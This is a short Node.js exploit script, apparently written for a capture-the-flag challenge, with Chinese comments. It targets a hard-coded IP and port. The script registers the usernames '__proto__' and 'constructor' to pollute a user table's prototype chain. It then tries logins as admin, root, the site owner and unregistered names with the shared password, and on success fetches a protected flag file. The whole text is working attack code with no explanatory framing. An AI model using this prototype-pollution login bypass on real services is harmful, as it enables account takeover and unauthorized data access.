// probe54: 用 __proto__ 注册污染用户表的原型链，再试任意未注册用户名 + 该密码登录
const HOST = '110.42.47.164';
const PORT = process.env.PORT || 32042;
const BASE = `http://${HOST}:${PORT}`;

async function j(path, opt = {}) {
  const r = await fetch(BASE + path, opt);
  const t = await r.text();
  let d = null; try { d = JSON.parse(t); } catch { d = t; }
  return { status: r.status, data: d, sc: r.headers.get('set-cookie') || '', raw: t };
}
const sidOf = (sc) => (sc.match(/sid=([0-9a-f]+)/) || [])[1];
const reg = (u, p) => j('/api/register', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: p }) });
const login = (u, p) => j('/api/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: p }) });
const me = (sid) => j('/api/me', { headers: { cookie: 'sid=' + sid } });
const cos = (sid) => j('/cos/blog-assets-1250000000/flag-part2.txt', { headers: sid ? { cookie: 'sid=' + sid } : {} });

const PW = 'prototest123';
(async () => {
  console.log('=== 端口', PORT);
  console.log('base: register __proto__ =>', JSON.stringify(await reg('__proto__', PW)));
  console.log('base: register constructor =>', JSON.stringify(await reg('constructor', PW)));

  const targets = ['站主', 'zhanzhu', 'siteowner', 'admin', 'root', 'administrator', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master', 'sys', 'web', 'www', 'tmp', 'dev', 'ftp', 'dns',
    'zzzznonexist1', 'qqq_never_reg', 'totally_new_user', 'a_very_new_one'];
  for (const u of targets) {
    const r = await login(u, PW);
    if (r.status === 200) {
      const sid = sidOf(r.sc);
      const m = await me(sid);
      const c = await cos(sid);
      console.log(`  !! LOGIN 200  ${u}  me=${JSON.stringify(m.data)}  cos=${c.status}:${c.raw.length}`);
      if (c.status === 200) console.log('  FLAG PART2 =>', c.raw);
    } else {
      console.log(`  ${r.status}  ${u}`);
    }
  }
})();
